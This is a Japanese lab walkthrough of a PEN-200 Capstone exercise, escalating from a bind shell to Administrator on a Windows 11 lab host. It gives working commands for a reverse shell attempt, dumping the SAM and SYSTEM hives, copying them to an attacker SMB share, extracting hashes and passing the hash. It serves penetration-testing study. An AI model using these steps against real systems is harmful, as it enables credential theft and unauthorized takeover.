# Bind Shell → SeImpersonate(失敗) → SeBackupPrivilege → SAM/SYSTEM奪取 → PtH(RID 500) → Administrator

## 概要
- 対象: CLIENTWK222（Windows 11, build 22000 / Capstone Lab）
- テーマ: 用意されたbind shell(port 4444)からの権限昇格チェーン
- ゴール: `C:\Users\enterpriseadmin\Desktop\flag.txt`
- ラボ: PEN-200 Windows権限昇格編 Capstone Lab
- ※IPはラボインスタンスで変わる。以下 `<target>` で表記

## 最終的に通った手順

### 1. 初期アクセス
```bash
nc -nv <target> 4444
```
- `nc.exe`が`C:\Services`に置かれていたのはラボが用意した正規の侵入経路（バックドアではない）
- 接続すると`enterpriseuser`としてシェル取得

### 2. 権限確認
```cmd
whoami /priv
```
- `SeImpersonatePrivilege: Enabled` → Potato系が候補に
- `SeBackupPrivilege`/`SeRestorePrivilege`も有効 → ハイブ直接窃取ルートも候補に

### 3. Token Impersonation（SigmaPotato）を試す → 失敗
```cmd
SigmaPotato.exe --revshell <kali_IP> <port>
```
```
[+] Starting Pipe Server...
[+] Created Pipe Name: \\.\pipe\SigmaPotato\pipe\epmapper
[-] Error! Exception: Access is denied. (Exception from HRESULT: 0x80070005 (E_ACCESSDENIED))
```
- `SeImpersonatePrivilege`はEnabledのままなので、権限不足が原因ではない
- 切り分け：
  ```cmd
  powershell -Command "Get-MpComputerStatus | Select RealTimeProtectionEnabled"
  sc query spooler
  ```
  - Spoolerは**STOPPED** → PrintSpooferは使用不可
- SigmaPotato特有のトリガー（Event Log/OXIDリゾルバ経由）が何らかの理由で弾かれていると判断し、このルートは保留

### 4. 方向転換：SeBackupPrivilegeでSAM/SYSTEMハイブを直接取得
```cmd
reg save hklm\sam sam.hive
reg save hklm\system system.hive
```
- Potato系の成功待ちをせず、**既に有効な別の権限で直接目的を達成するルート**に切替

### 5. Kaliへの転送（SMBサーバー方式）
```bash
# Kali側
impacket-smbserver share . -smb2support
```
```cmd
:: Windows側
copy sam.hive \\<kali_IP>\share\
copy system.hive \\<kali_IP>\share\
```

### 6. secretsdumpでハッシュ抽出
```bash
impacket-secretsdump -sam sam.hive -system system.hive LOCAL
```
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<NThash_500>:::
...
enterpriseadmin:1001:aad3b435b51404eeaad3b435b51404ee:<NThash_1001>:::
...
```

### 7. PtHで`enterpriseadmin`(RID 1001)を試す → 失敗
```bash
impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:<NThash_1001> enterpriseadmin@<target>
# -> [-] share 'ADMIN$' is not writable. / 'C$' is not writable.

evil-winrm -i <target> -u enterpriseadmin -H <NThash_1001>
# -> WinRM::WinRMAuthorizationError
```

### 8. PtHで`Administrator`(RID 500)に切替 → 成功
```bash
impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:<NThash_500> administrator@<target>
# または
evil-winrm -i <target> -u administrator -H <NThash_500>
```
- SYSTEM相当のアクセスを取得

### 9. フラグ回収
```cmd
type C:\Users\enterpriseadmin\Desktop\flag.txt
```

## ハマりどころと学び

### 1. Potato系のAccess Deniedは「権限が無い」とは限らない
- `whoami /priv`で`SeImpersonatePrivilege: Enabled`でも、ツール固有のトリガー経路（DCOM/BITS/Event Log/Print Spooler等）が環境側で塞がれていれば失敗する
- `sc query <service>`でそのPotato亜種が依存するサービスの状態を先に確認するとツール選定が速い（Spooler稼働→PrintSpoofer、不稼働→GodPotato等）
- 1つのPotato系で詰まっても、**別の昇格可能な権限（SeBackupPrivilege等）が同時にある場合はそちらを優先する**のもアリ。無理にToken Impersonationに固執しない

### 2. ハイブ転送後は必ずファイルサイズを確認する
- 1回目の転送で`sam.hive`と`system.hive`が**全く同じファイルサイズ**になっており、`secretsdump`が
  ```
  [-] SAM hashes extraction failed: 'NoneType' object is not subscriptable
  ```
  で失敗した
- SAMは通常数十KB、SYSTEMは数十MB〜で**サイズが大きく異なる**のが正常。同一サイズは転送/保存ミスの明確なサイン
- `ls -la` / `md5sum`で気づける

### 3. PtHが通らない時はRID（UID）を疑う — UACリモート制限
- `enterpriseadmin`（RID 1001、ローカル管理者グループ所属に見える）でPtHを試すと
  - psexec → `ADMIN$`/`C$`が書き込み不可
  - evil-winrm → `WinRMAuthorizationError`
- これは**UAC Remote Restriction（Local Account Token Filter Policy）**の仕様によるもの。RID **500**（本物のビルトインAdministrator）以外のローカルアカウントは、ネットワーク経由ログイン時にトークンがフィルタされ管理者権限相当の操作ができなくなる（デフォルト設定）
- secretsdumpの出力で`<username>:<RID>:...`の**RID部分を必ず確認**し、PtHで管理者権限が必要な操作をする場合は**RID 500のAdministratorを優先して使う**のが鉄則
- 「ローカル管理者グループに入っているように見えるアカウント」≠「リモートから管理者として振る舞えるアカウント」

## 定石として覚えておく
- `SeImpersonatePrivilege`のPotato系で詰まったら、他の有効な権限（`SeBackupPrivilege`等）で迂回できないか`whoami /priv`を見直す
- ハイブ（SAM/SYSTEM/SECURITY）転送後は**サイズ確認がほぼ必須**の健全性チェック
- secretsdumpでハッシュが複数取れたら、**RID 500を最優先**でPtHを試す。他のRIDの管理者相当アカウントはUACリモート制限で弾かれることがある

## 参考
- UAC Remote Restrictions / LocalAccountTokenFilterPolicy: https://learn.microsoft.com/en-us/troubleshoot/windows-server/windows-security/user-account-control-and-remote-restriction
- GodPotato: https://github.com/BeichenDream/GodPotato
- SigmaPotato: https://github.com/tylerdotrar/SigmaPotato
